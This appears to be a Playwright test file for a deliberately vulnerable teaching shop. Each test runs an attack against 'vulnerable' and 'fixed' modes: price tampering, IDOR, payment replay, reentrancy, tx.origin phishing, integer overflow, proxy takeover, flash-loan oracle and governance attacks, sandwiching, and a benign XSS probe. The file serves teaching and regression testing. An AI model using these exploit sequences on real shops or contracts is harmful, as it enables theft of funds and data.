// Provas das 4 falhas PLANTADAS nesta loja didatica (nao e um scanner: cada teste conhece a falha).
// Contra SHOP_MODE=vulnerable a falha DEVE ser explorada (PASS = prova); contra fixed DEVE ser bloqueada.
import { test, expect } from '@playwright/test';
import { encodeFunctionData, parseAbi } from 'viem';
import { generatePrivateKey, privateKeyToAddress } from 'viem/accounts';
import { MODE, MOCK, chainTools, fakeHash, newSession, order } from './helpers.js';

const VULN = MODE === 'vulnerable';

test('preco: total vindo do cliente no checkout', async ({ playwright, baseURL }) => {
  const s = await newSession(playwright, baseURL);
  await s.post('/api/cart', { data: { dishId: 'd3', qty: 1 } }); // 48 unidades (0.48 ETH)
  const r = await (await s.post('/api/checkout', { data: { total: 1 } })).json();
  expect(r.total === 1, `total do pedido: ${r.total} (real: 48)`).toBe(VULN);
  await s.dispose();
});

test('idor: ler pedido de outra pessoa em GET /orders/:id', async ({ playwright, baseURL }) => {
  const dono = await newSession(playwright, baseURL), intruso = await newSession(playwright, baseURL);
  const { orderId } = await order(dono);
  const r = await intruso.get(`/orders/${orderId}`);
  const leu = r.status() === 200 && (await r.json()).id === orderId;
  expect(leu, `status ${r.status()}`).toBe(VULN);
  await Promise.all([dono.dispose(), intruso.dispose()]);
});

test('pagamento: txHash reutilizado, valor baixo, destinatario e tesouraria errados', async ({ playwright, baseURL }) => {
  const s = await newSession(playwright, baseURL);
  const pay = async (o, txHash) => (await s.post(`/api/orders/${o.orderId}/pay`, { data: { txHash } })).ok();
  const t = MOCK ? null : await chainTools();
  const P = t?.payer; // pagador = carteira que deposita (mock: endereco ficticio)
  const o1 = await order(s, 'd1', {}, P), o2 = await order(s, 'd1', {}, P);
  // o pagamento legitimo do pedido 1 tem de funcionar nas duas variantes
  const legit = MOCK ? fakeHash() : await t.deposit(o1.payTo, BigInt(o1.totalWei));
  expect(await pay(o1, legit)).toBe(true);
  // (a) replay: o MESMO txHash pagando outro pedido
  expect(await pay(o2, legit), 'replay do txHash').toBe(VULN);
  if (MOCK) return; // valor e destinatario exigem a chain real (rede no ar)
  // (b) valor: 1 wei "paga" um pedido de 0.30 ETH
  const o3 = await order(s, 'd1', {}, P);
  expect(await pay(o3, await t.deposit(o3.payTo, 1n)), 'valor menor que o total').toBe(VULN);
  // (c) destinatario: o valor certo, mas para outra carteira
  const o4 = await order(s, 'd1', {}, P);
  expect(await pay(o4, await t.deposit(t.other, BigInt(o4.totalWei))), 'destinatario errado').toBe(VULN);
  // (d) pagador: deposito valido, mas o pedido declara OUTRO pagador
  const o5 = await order(s, 'd1', {}, t.other);
  expect(await pay(o5, await t.deposit(o5.payTo, BigInt(o5.totalWei))), 'pagador diferente do declarado').toBe(VULN);
  // (e) tesouraria: deposito na treasury do OUTRO modo
  const o6 = await order(s, 'd1', {}, P);
  const wrong = o6.mode === 'vulnerable' ? t.treasuries.fixed : t.treasuries.vulnerable;
  expect(await pay(o6, await t.deposit(wrong, BigInt(o6.totalWei))), 'deposito na tesouraria errada').toBe(VULN);
  await s.dispose();
});

test('tesouraria: withdrawAll() por quem nao e o dono (simulado, nao drena)', async () => {
  if (MOCK) return;
  const t = await chainTools();
  const to = t.treasuries[MODE];
  const passou = await t.pub.call({ account: t.payer, to, data: '0x853828b6' }).then(() => true, () => false);
  expect(passou, 'withdrawAll() de um nao-dono').toBe(VULN);
});

test('phishing: carteira usa tx.origin, isca drena so no modo vulneravel', async () => {
  if (MOCK) return;
  const t = await chainTools();
  // vitima (t.otherWallet) implanta a propria carteira-vitima e vira a dona; atacante (t.wallet)
  // implanta a isca apontando pra ela. Espelha TxOriginPhishing.t.sol (vm.prank(victim, victim)).
  const name = MODE === 'vulnerable' ? 'TxOriginWallet' : 'TxOriginWalletFixed';
  const victimWallet = await t.deployContract(t.otherWallet, name, name, [], t.parseEther('1'));
  const attacker = await t.deployContract(t.wallet, 'PhishingAttacker', 'PhishingAttacker', [victimWallet, t.payer]);
  const antes = await t.pub.getBalance({ address: t.payer });
  const passou = await t.otherWallet.sendTransaction({ to: attacker, data: t.CLAIM_REWARD_SELECTOR })
    .then(async (hash) => { await t.pub.waitForTransactionReceipt({ hash }); return true; })
    .catch(() => false);
  expect(passou, 'claimReward() assinado pela vitima').toBe(VULN);
  if (VULN) expect(await t.pub.getBalance({ address: t.payer }) > antes, 'atacante recebeu o ETH').toBe(true);
});

test('reentrancy: cofre manda ETH antes de zerar o saldo, atacante drena so no modo vulneravel', async () => {
  if (MOCK) return;
  const t = await chainTools();
  // cofre ja existe fixo desde o Deploy.s.sol (nao precisa criar vitima, como no phishing).
  const vault = t.vaults[MODE];
  const attacker = await t.deployContract(t.wallet, 'ReentrancyAttacker', 'ReentrancyAttacker', [vault]);
  const hash = await t.wallet.sendTransaction({ to: attacker, data: t.ATTACK_SELECTOR, value: t.parseEther('1') });
  await t.pub.waitForTransactionReceipt({ hash });
  const stolen = await t.pub.readContract({ address: attacker, abi: [{ name: 'stolenBalance', type: 'function', stateMutability: 'view', inputs: [], outputs: [{ type: 'uint256' }] }], functionName: 'stolenBalance' });
  // vulneravel: a reentrada drena mais do que o 1 ETH depositado. corrigido: so recebe o proprio deposito.
  expect(stolen > t.parseEther('1'), `ETH roubado: ${stolen}`).toBe(VULN);
});

test('overflow: batchTransfer com unchecked cria tokens do nada, so no modo vulneravel', async () => {
  if (MOCK) return;
  const t = await chainTools();
  const abi = parseAbi(['function batchTransfer(address[] receivers, uint256 value)', 'function balanceOf(address) view returns (uint256)']);
  const token = t.lab.unchecked[MODE];
  // receptores novos a cada execucao: `balanceOf += valor` e checado, reusar um receptor estouraria na 2a vez
  const [r1, r2] = [privateKeyToAddress(generatePrivateKey()), privateKeyToAddress(generatePrivateKey())];
  const half = 2n ** 255n; // 2 receptores x 2^255 = 2^256 -> 0 dentro do unchecked
  // gas fixo: se reverter, a tx e minerada mesmo assim (sem depender do estimateGas)
  const hash = await t.wallet.sendTransaction({ to: token, data: encodeFunctionData({ abi, functionName: 'batchTransfer', args: [[r1, r2], half] }), gas: 200000n });
  const receipt = await t.pub.waitForTransactionReceipt({ hash });
  const passou = receipt.status === 'success';
  expect(passou, 'batchTransfer sem saldo').toBe(VULN);
  const bal = await t.pub.readContract({ address: token, abi, functionName: 'balanceOf', args: [r1] });
  expect(bal >= half, `saldo criado do nada: ${bal}`).toBe(VULN);
});

test('proxy: initialize() aberto deixa o atacante tomar o proxy, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const initAbi = parseAbi(['function initialize(address)']);
  let proxy;
  if (VULN) { // dev implanta e "esquece" initialize(): a janela fica aberta
    const logic = await t.deployContract(t.wallet, 'UninitializedProxy', 'VaultLogic');
    proxy = await t.deployContract(t.wallet, 'UninitializedProxy', 'VaultProxy', [logic], t.parseEther('1'));
  } else { // corrigido: deploy + initialize atomicos; so depois entra o ETH
    const logic = await t.deployContract(t.wallet, 'UninitializedProxyFixed', 'VaultLogicFixed');
    const initData = encodeFunctionData({ abi: initAbi, functionName: 'initialize', args: [t.payer] });
    proxy = await t.deployContract(t.wallet, 'UninitializedProxyFixed', 'VaultProxyFixed', [logic, initData]);
    await t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to: proxy, value: t.parseEther('1') }) });
  }
  const s = await newSession(playwright, baseURL);
  const r = await (await s.post('/api/lab/proxy/attack', { data: { proxy } })).json();
  expect(r.initialize.ok, `initialize() pelo atacante: ${r.initialize.reason}`).toBe(VULN);
  expect(r.sweep.ok, `sweep() pelo atacante: ${r.sweep.reason}`).toBe(VULN);
  expect(await t.pub.getBalance({ address: proxy }) === 0n, 'proxy esvaziado').toBe(VULN);
  await s.dispose();
});

test('replay: a mesma assinatura autoriza varios saques, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const { vault } = await (await s.post('/api/lab/replay/new')).json();
  const { sig, amountWei } = await (await s.post('/api/lab/replay/sign', { data: { vault, to: t.payer } })).json();
  const abi = parseAbi(['function withdraw(address to, uint256 amount, bytes sig)']);
  const data = encodeFunctionData({ abi, functionName: 'withdraw', args: [t.payer, BigInt(amountWei), sig] });
  let ok = 0;
  for (let i = 0; i < 3; i++) { // 1 uso legitimo + 2 replays; gas fixo: se reverter a tx e minerada mesmo assim
    const r = await t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to: vault, data, gas: 200000n }) });
    if (r.status === 'success') ok++;
  }
  expect(ok, `saques aceitos com 1 assinatura: ${ok}`).toBe(VULN ? 3 : 1);
  expect(await t.pub.getBalance({ address: vault }), 'saldo do cofre').toBe(t.parseEther(VULN ? '3.5' : '4.5'));
  await s.dispose();
});

test('inflacao: o 1o depositor infla a cota e a vitima recebe 0 cotas, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const D = t.parseEther('10000');
  const { vault, token } = await (await s.post('/api/lab/vault/new', { data: { to: t.payer } })).json();
  await s.post('/api/lab/vault/eve', { data: { vault, action: 'inflate' } }); // Eve: deposita 1 unidade e doa 10.000
  const tokenAbi = parseAbi(['function approve(address,uint256) returns (bool)']), vaultAbi = parseAbi(['function deposit(uint256,address) returns (uint256)', 'function balanceOf(address) view returns (uint256)']);
  const send = async (to, abi, functionName, args) => t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to, data: encodeFunctionData({ abi, functionName, args }), gas: 400000n }) });
  await send(token, tokenAbi, 'approve', [vault, D]);
  await send(vault, vaultAbi, 'deposit', [D, t.payer]); // a vitima deposita 10.000
  const shares = await t.pub.readContract({ address: vault, abi: vaultAbi, functionName: 'balanceOf', args: [t.payer] });
  expect(shares === 0n, `cotas da vitima: ${shares}`).toBe(VULN);
  const r = await (await s.post('/api/lab/vault/eve', { data: { vault, action: 'redeem' } })).json();
  expect(BigInt(r.eveTokens) > D + 1n, `tokens da Eve ao final: ${r.eveTokens}`).toBe(VULN); // lucro no vulneravel, prejuizo no corrigido
  await s.dispose();
});

test('sanduiche: troca sem protecao de slippage e sanduichada, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const D = t.parseEther('10000');
  const n = await (await s.post('/api/lab/sandwich/new', { data: { to: t.payer } })).json(); // mercado + saldos; cotacao justa em n.quote
  const minOut = (BigInt(n.quote) * 98n) / 100n; // a vitima acha que esta protegida (2% de tolerancia)
  const front = await (await s.post('/api/lab/sandwich/eve', { data: { action: 'front' } })).json(); // 1) Eve compra antes
  const wait = async (to, abi, functionName, args) => t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to, data: encodeFunctionData({ abi, functionName, args }), gas: 500000n }) });
  await wait(n.tokenA, parseAbi(['function approve(address,uint256) returns (bool)']), 'approve', [n.router, D]);
  const swap = await wait(n.router, parseAbi(['function swapExactTokensForTokens(uint256,uint256,address,address,address,uint256) returns (uint256)']), 'swapExactTokensForTokens', [D, minOut, n.tokenA, n.tokenB, t.payer, BigInt(Math.floor(Date.now() / 1000) + 3600)]);
  const back = await (await s.post('/api/lab/sandwich/eve', { data: { action: 'back' } })).json(); // 3) Eve vende depois
  expect(swap.status === 'success', 'troca da vitima executada apesar do minOut').toBe(VULN);
  expect(BigInt(back.eveA) > BigInt(front.eveA), `Eve: ${front.eveA} -> ${back.eveA}`).toBe(VULN); // lucro no vulneravel, so taxas (prejuizo) no corrigido
  await s.dispose();
});

test('flash: oraculo spot manipulado por flash loan drena o pool, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const f = await (await s.post('/api/lab/flash/new', { data: {} })).json(); // alvo novo por execucao (o pool se gasta)
  const bal = (token, who) => t.pub.readContract({ address: token, abi: parseAbi(['function balanceOf(address) view returns (uint256)']), functionName: 'balanceOf', args: [who] });
  const pool0 = await bal(f.tokenA, f.pool);
  const atk = await t.deployContract(t.wallet, 'FlashLoanOracleAttacker', 'FlashLoanOracleAttacker', [f.tokenA, f.tokenB, f.amm, f.lender, f.pool, t.payer]);
  const hash = await t.wallet.sendTransaction({ to: atk, data: encodeFunctionData({ abi: parseAbi(['function attack(uint256)']), functionName: 'attack', args: [t.parseEther('20000')] }), gas: 2_000_000n });
  await t.pub.waitForTransactionReceipt({ hash });
  const profit = await bal(f.tokenA, t.payer), pool1 = await bal(f.tokenA, f.pool);
  expect(profit > 0n, `lucro do atacante: ${profit}`).toBe(VULN);
  expect(pool1 < pool0, `pool: ${pool0} -> ${pool1}`).toBe(VULN);
  await s.dispose();
});

test('liquidacao: preco spot manipulado liquida posicao saudavel, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const l = await (await s.post('/api/lab/liq/new', { data: { to: t.payer } })).json(); // mercado novo; a vitima e o comprador do e2e
  const send = async (to, abi, fn, args) => t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to, data: encodeFunctionData({ abi: parseAbi(abi), functionName: fn, args }), gas: 600000n }) });
  await send(l.tokenB, ['function approve(address,uint256) returns (bool)'], 'approve', [l.lend, t.parseEther('10000')]);
  await send(l.lend, ['function depositCollateral(uint256)'], 'depositCollateral', [t.parseEther('10000')]);
  await send(l.lend, ['function borrow(uint256)'], 'borrow', [t.parseEther('7000')]);
  const isLiq = () => t.pub.readContract({ address: l.lend, abi: parseAbi(['function isLiquidatable(address) view returns (bool)']), functionName: 'isLiquidatable', args: [t.payer] });
  expect(await isLiq(), 'comeca saudavel').toBe(false);
  await s.post('/api/lab/liq/eve', { data: { lend: l.lend, action: 'dump' } });
  expect(await isLiq(), 'depois da manipulacao a posicao parece insolvente').toBe(VULN);
  const r = await (await s.post('/api/lab/liq/eve', { data: { lend: l.lend, action: 'liquidate' } })).json();
  expect(r.ok, `liquidacao pela Eve: ${r.reason}`).toBe(VULN);
  await s.dispose();
});

test('governanca: flash loan de tokens vota e leva o tesouro, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const g = await (await s.post('/api/lab/gov/new', { data: {} })).json(); // governor + tesouro novos por execucao
  const atk = await t.deployContract(t.wallet, 'GovFlashAttacker', 'GovFlashAttacker', [g.lender, g.gov]);
  const govAbi = parseAbi(['function propose(address) returns (uint256)']);
  const id = (await t.pub.simulateContract({ account: t.payer, address: g.gov, abi: govAbi, functionName: 'propose', args: [atk] })).result;
  await t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to: g.gov, data: encodeFunctionData({ abi: govAbi, functionName: 'propose', args: [atk] }), gas: 500000n }) });
  const hash = await t.wallet.sendTransaction({ to: atk, data: encodeFunctionData({ abi: parseAbi(['function attack(uint256,uint256)']), functionName: 'attack', args: [id, t.parseEther('1000')] }), gas: 2_000_000n });
  await t.pub.waitForTransactionReceipt({ hash });
  expect(await t.pub.getBalance({ address: atk }) === t.parseEther('2'), 'tesouro tomado').toBe(VULN);
  expect(await t.pub.getBalance({ address: g.gov }) === 0n, 'governor esvaziado').toBe(VULN);
  await s.dispose();
});

test('readonly: price() distorcida no callback do saque liquida posicao saudavel, so no modo vulneravel', async ({ playwright, baseURL }) => {
  if (MOCK) return;
  const t = await chainTools();
  const s = await newSession(playwright, baseURL);
  const r = await (await s.post('/api/lab/ro/new', { data: {} })).json(); // pool + consumidor novos por execucao
  const roAbi = parseAbi(['function deposit() payable', 'function registerDebt(uint256)', 'function attack(address) payable', 'function liquidated(address) view returns (bool)']);
  const tx = async (to, fn, args = [], value) => t.pub.waitForTransactionReceipt({ hash: await t.wallet.sendTransaction({ to, data: encodeFunctionData({ abi: roAbi, functionName: fn, args }), value, gas: 2_000_000n }) });
  await tx(r.pool, 'deposit', [], t.parseEther('1'));        // vitima: 1 ETH de colateral
  await tx(r.lender, 'registerDebt', [t.parseEther('0.8')]); // divida de 0,8: saudavel
  const atk = await t.deployContract(t.wallet, 'ReadOnlyReentrancyAttacker', 'ReadOnlyReentrancyAttacker', [r.pool, r.lender]);
  const rc = await tx(atk, 'attack', [t.payer], t.parseEther('1'));
  expect(rc.status === 'success', 'attack() nao reverteu').toBe(VULN);
  const liq = await t.pub.readContract({ address: r.lender, abi: roAbi, functionName: 'liquidated', args: [t.payer] });
  expect(liq, 'posicao saudavel liquidada').toBe(VULN);
  await s.dispose();
});

test('xss: script injetado no termo da busca', async ({ page }) => {
  // payload inofensivo: so marca window.__xss; nao envia nada para lugar nenhum
  await page.goto(`/search?q=${encodeURIComponent('<img src=x onerror="window.__xss=1">')}`);
  const executou = await page.waitForFunction(() => window.__xss === 1, null, { timeout: 3000 }).then(() => true, () => false);
  expect(executou).toBe(VULN);
});
